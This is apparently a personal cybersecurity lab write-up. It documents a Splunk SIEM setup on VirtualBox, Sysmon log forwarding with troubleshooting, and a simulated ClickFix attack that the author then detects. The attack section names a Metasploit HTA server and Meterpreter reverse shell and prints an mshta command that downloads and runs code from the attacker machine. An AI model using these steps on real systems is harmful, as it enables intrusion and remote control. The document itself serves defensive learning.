# SOC Lab (Splunk) --- Project Documentation

*Personal security lab built locally with VirtualBox as part of a career
transition into cybersecurity, with a focus on junior SOC analyst and
penetration-testing skills.*

## 1. Project Objectives

The objective of this project is to understand how a Security Operations
Center (SOC) works end to end. This involves building an isolated
network infrastructure, deploying a SIEM solution (Splunk), collecting
Windows and Sysmon logs, and simulating attacks from a Kali Linux
machine in order to develop detection rules and map observed activity to
MITRE ATT&CK techniques.

The goal is not to build a perfect lab on the first attempt. It is also
to document the issues encountered and how they were resolved. This
process can be more valuable in a job interview than presenting an
installation in which nothing went wrong.

## 2. Network Architecture

### VirtualBox NAT Network

-   **Name:** `SOC-Lab`
-   **Network range:** `10.10.10.0/24`
-   **DHCP:** Disabled --- all machines use static IP addresses
-   **Gateway:** `10.10.10.1`
-   **DNS:** `1.1.1.1`

### Virtual Machines

  -----------------------------------------------------------------------
  Machine           Role              Operating system  IP address
  ----------------- ----------------- ----------------- -----------------
  SRV-SOC           SIEM server       Ubuntu Server     `10.10.10.10`
                    (Splunk)          26.04             

  Analyst           Analyst           Ubuntu Desktop    `10.10.10.11`
                    workstation /     26.04             
                    Splunk access                       

  Windows           Victim machine    Windows 11        `10.10.10.12`

  Kali Linux        Attacker machine  Kali Linux        `192.168.1.33`
                                                        (external
                                                        network)
  -----------------------------------------------------------------------

![](images/image-2a991f0118789d12.png)

*Figure 1 --- SIEM architecture: SRV-SOC (the Splunk server) collects
logs from the Windows victim machine, which is targeted from Kali
Linux.*

![VirtualBox NAT Network Manager](images/image-e51636ea3936a742.png)

*Figure 2 --- VirtualBox NAT Network Manager: SOC-Lab network
(`10.10.10.0/24`) with DHCP disabled.*

![VirtualBox virtual machine list](images/image-3694327df3953682.png)

*Figure 3 --- Virtual machines in VirtualBox and their allocated
resources.*

### Design Choices

-   **NAT Network instead of standard NAT:** This allows the virtual
    machines to communicate with one another while retaining Internet
    access. Standard NAT mode isolates each virtual machine from the
    others.
-   **Static IP addresses instead of DHCP:** Static addresses are easier
    to document and make the lab more reproducible. They also prevent
    unexpected address changes between VM restarts.
-   **Remote administration over SSH:** Port forwarding is configured on
    the NAT Network (`127.0.0.1:2222` on the host → `10.10.10.10:22` on
    SRV-SOC). This makes it possible to administer SRV-SOC from a
    Windows terminal whose window can be resized.

### Issues Encountered

-   **Virtual machine created without a hard disk:** The Analyst VM had
    been recreated without an attached virtual disk. As a result, it
    booted from the installation ISO instead of the installed operating
    system and displayed a "login incorrect" message. The issue was
    resolved by reinstalling the VM with a dynamically allocated 25--30
    GB disk.
-   **Frozen login screen (keyboard and mouse not detected):** This was
    caused by the VMSVGA graphics controller, which was incompatible
    with the Linux kernel used by this VM
    (`vmwgfx: unsupported hypervisor`). The issue was resolved by
    switching the graphics controller to **VBoxSVGA**, allocating 128 MB
    of video memory and disabling 3D acceleration.
-   **QWERTY keyboard layout instead of AZERTY:** This was fixed with
    `localectl set-keymap fr` and `localectl set-x11-keymap fr`,
    followed by the keyboard settings in the GNOME desktop environment.

## 3. Splunk Installation

**Selected SIEM: Splunk Enterprise (free license, 500 MB/day).** Splunk
was selected because it is straightforward to install (a single `.deb`
package), provides a full-featured web interface out of the box, and is
widely used in enterprise environments.

### Installation Steps

1.  Download the `.deb` package from the Splunk website. Copy the `wget`
    download link and transfer the package to SRV-SOC using `scp`.
2.  Install the package: `sudo dpkg -i splunk-*.deb`
3.  Start Splunk for the first time and create the administrator
    account: `sudo /opt/splunk/bin/splunk start --accept-license`
4.  Enable automatic startup at boot:
    `sudo /opt/splunk/bin/splunk enable boot-start`

![Splunk download page](images/image-cfccc53d3ee52f32.png)

*Figure 4 --- Splunk download page: version 10.6.2.5, `.deb` package.*

![SCP transfer and dpkg installation](images/image-66f90c717e01bf6e.png)

*Figure 5 --- Successful SCP transfer, followed by installation of the
package with `dpkg -i` on SRV-SOC.*

![Splunk web interface](images/image-62c16cb3df10327d.png)

*Figure 6 --- Splunk web interface and addition of the SRV-SOC address
to `/etc/hosts`: login screen and dashboard.*

### Issues Encountered and Resolved

**Insufficient disk space (11 GB total, 48% already used)**

Installation of the Splunk package (1.5 GB) failed with the error
`No space left on device`. The issue was resolved by increasing the
virtual disk size to 40 GB in VirtualBox, then expanding the partition
and LVM logical volume in the operating system:

``` bash
sudo growpart /dev/sda 3
sudo pvresize /dev/sda3
sudo lvextend -l +100%FREE /dev/mapper/ubuntu--vg-ubuntu--lv
sudo resize2fs /dev/mapper/ubuntu--vg-ubuntu--lv
```

**Splunk would not start automatically at boot**

The `enable boot-start` command installs a traditional `init.d` script
rather than a native systemd unit. The service failed to start and
returned the error *"Running Splunk Enterprise as root is deprecated"*.
The issue was resolved by adding the `--run-as-root` flag to the startup
command in `/etc/init.d/splunk`.

*Note for future improvements: in a production environment, Splunk
should run under a dedicated service account rather than as root, in
order to follow the principle of least privilege. Running it as root was
accepted in this lab to keep the setup simple.*

## 4. Log Collection

### Universal Forwarder (Windows)

The Splunk Universal Forwarder was installed on the Windows VM and
configured to send data to `10.10.10.10:9997` (the receiving indexer on
SRV-SOC).

![Universal Forwarder installation](images/image-ec9d80487a4e7ac9.png)

*Figure 7 --- Universal Forwarder installation screen: receiving indexer
set to `10.10.10.10:9997`.*

**Configured data sources** (`inputs.conf`):

``` ini
[WinEventLog://Application]
disabled = 0
index = main

[WinEventLog://System]
disabled = 0
index = main

[WinEventLog://Security]
disabled = 0
index = main

[WinEventLog://Microsoft-Windows-Sysmon/Operational]
disabled = false
index = main
```

### Sysmon

Sysmon was installed with the **SwiftOnSecurity** reference
configuration (`sysmonconfig-export.xml`). This configuration provides
much broader event coverage than the default configuration, including
process creation, network connections, and file and registry changes.

![Successful Sysmon installation](images/image-0edeee655919f8a8.png)

*Figure 8 --- Sysmon successfully installed: the `sysmon64` service is
running.*

![Sysmon verification in Splunk](images/image-4c9b460ba1e900b8.png)

*Figure 9 --- Sysmon events verified in Splunk using
`sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational"`: 2,805
events.*

### Issues Encountered and Resolved

**Sysmon events were not appearing in Splunk, even though the service
was running**

The Security, System and Application logs were being forwarded normally,
but no Sysmon events appeared in Splunk. The Windows Application log
confirmed that Sysmon was generating events (`Get-WinEvent`), and
`btool` confirmed that the input configuration had been loaded. The
Universal Forwarder's log eventually revealed the cause:

``` text
errorCode=5 (Access Denied)
Could not subscribe to Windows Event Log channel 'Microsoft-Windows-Sysmon/Operational'
```

The `SplunkForwarder` service runs under the virtual account
`NT SERVICE\SplunkForwarder`. By default, this account does not have
permission to read the Sysmon channel, unlike the standard Windows event
logs. The issue was resolved by adding the service account to the
**Event Log Readers** group, using the language-independent SID
`S-1-5-32-573`:

``` powershell
Add-LocalGroupMember -SID "S-1-5-32-573" -Member "NT SERVICE\SplunkForwarder"
```

Restarting the service alone was not sufficient. The VM had to be
**fully rebooted** for the service account's updated security token to
take effect.

## 5. Verifying Log Collection

The following SPL searches were used to verify log collection:

``` spl
index=main host=Windows
sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational"
sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational" | stats count by EventCode
```

## 6. Attack Scenario: ClickFix

**Attack vector:** A malicious web page imitates a security alert and
asks the victim to copy a command to the clipboard and execute it using
`Win+R`. This is a social engineering technique whose use has been
increasing. It can bypass many perimeter security controls because the
command is executed through direct user interaction.

**Attacker infrastructure (Kali Linux):**

-   Metasploit module: `exploit/windows/misc/hta_server`
-   Payload: `windows/x64/meterpreter/reverse_tcp`
-   The malicious HTML page is hosted locally using
    `python3 -m http.server`.
-   Windows Defender was disabled on the victim machine for this test
    because Windows detected the payload being used. This was an
    intentional choice: the objective was not to test EDR evasion.

![Metasploit HTA server started](images/image-3dd66ba1d1b9006b.png)

*Figure 10 --- Metasploit module `exploit/windows/misc/hta_server`
started; generated URL begins with `http://192.168.1.33:8080/`.*

**Execution on the victim machine:**

1.  Open the malicious page and click **Copy**.
2.  Press `Win+R`, then `Ctrl+V`, and press Enter. This executes
    `mshta.exe http://<kali>:8080/<file>.hta`.
3.  `mshta.exe` downloads and executes the `.hta` file, which launches a
    Base64-encoded PowerShell command.
4.  The payload establishes a Meterpreter session back to Kali Linux.

![ClickFix page with the Run dialog showing the malicious
command](images/image-2dfb74d7de471297.png)

*Figure 11 --- ClickFix page on the victim machine, with the `mshta.exe`
command pasted into the Run dialog (bottom left).*

![Meterpreter session established](images/image-765a067b7e8fa6de.png)

*Figure 12 --- Meterpreter session established (`WINDOWS\\windows`,
`getuid`).*

**Result:** Initial access was obtained as `WINDOWS\windows`. No
persistence mechanism was installed. Windows Defender became active
again when the VM was rebooted, which would have made the payload
ineffective.

### Windows Defender Disablement --- An Indicator in Its Own Right

Before the payload was executed, disabling real-time protection
generated an event that could be investigated:

``` spl
sourcetype="WinEventLog:Application" EventCode=15 Message="*SNOOZED*"
```

This activity maps to **T1562.001 (Impair Defenses)**. In a real
environment, this type of event should almost always trigger an
investigation. Antivirus protection should not be disabled without a
known and authorized administrative action.

![Windows Defender disablement event in
Splunk](images/image-9e382f1733eef298.png)

*Figure 13 --- Windows Defender disablement and the
`EventCode=15 SNOOZED` event in Splunk.*

## 7. Detection and Investigation

### Reconstructing the Attack Chain in Splunk

A single SPL search reconstructs the observed activity in chronological
order:

``` spl
sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational" (EventCode=1 OR EventCode=3) (Image="*mshta.exe" OR ParentImage="*mshta.exe" OR DestinationPort=4444)
| sort _time
| table _time, EventCode, ComputerName, User, ParentImage, Image, CommandLine, DestinationIp, DestinationPort
```

**Observed sequence:**

``` text
08:00:21  explorer.exe   → mshta.exe       "mshta.exe http://192.168.1.33:8080/mljBaikYPwu.hta"
08:00:24  mshta.exe      → powershell.exe  "-nop -w hidden -e aQBm..." (encoded payload)
08:01:03  powershell.exe → outbound network connection
```

![Full attack chain in Splunk](images/image-3be5c3331bb8fc56.png)

*Figure 14 --- Full attack chain (14 events): `explorer.exe` →
`mshta.exe` → `powershell.exe` → outbound network connection.*

### Payload Analysis

The encoded PowerShell script was decoded using CyberChef (**From
Base64** + **Decode text UTF-16LE**). The decoded content revealed a
reflective Meterpreter loader: it decompresses data in memory using
`GzipStream` and `MemoryStream`, then executes it without writing the
payload to disk. This is a common defense-evasion technique.

Combined with the outbound connection over port `4444` (a non-standard
port), this sequence provides indicators strongly suggestive of a
compromise, even without prior knowledge of the exact payload.

![PowerShell payload decoded using
CyberChef](images/image-9c6a7c66f7821b84.png)

*Figure 15 --- PowerShell payload decoded using CyberChef (reflective
Meterpreter loader).*

### Splunk Alert

A detection was saved as an alert with **Critical** severity and
configured to add triggered instances to the alert history:

``` spl
sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 Image="*mshta.exe" ParentImage="*explorer.exe"
```

![Splunk alert configured in real-time
mode](images/image-4cdf88e3cb3430a6.png)

*Figure 16 --- Alert configured in real-time mode (Critical severity,
Add to Triggered Alerts).*

![Alert enabled in Splunk](images/image-6c09e1cbcd4c305a.png)

*Figure 17 --- "Suspicious mshta.exe execution from Explorer" alert
enabled (Status: Enabled).*

### Mapping MITRE ATT&CK

| Étape | Tactique | Technique | ID |
| --- | --- | --- | --- |
| Windows Defender disabled | Defense Evasion | Impair Defenses: Disable or Modify Tools | T1562.001 |
| ClickFix interaction and execution of the pasted command | Execution | User Execution: Malicious Link | T1204.001 |
| `mshta.exe` launched with a remote URL | Execution / Defense Evasion | System Binary Proxy Execution: Mshta | T1218.005 |
| Encoded PowerShell command | Execution | Command and Scripting Interpreter: PowerShell | T1059.001 |
| Reflextive lading in memory | Defense Evasion | Reflective Code Loading | T1620 |
| Outbound connection to the Control C2 server | Command and Control | Non-Standard Port | T1571 |
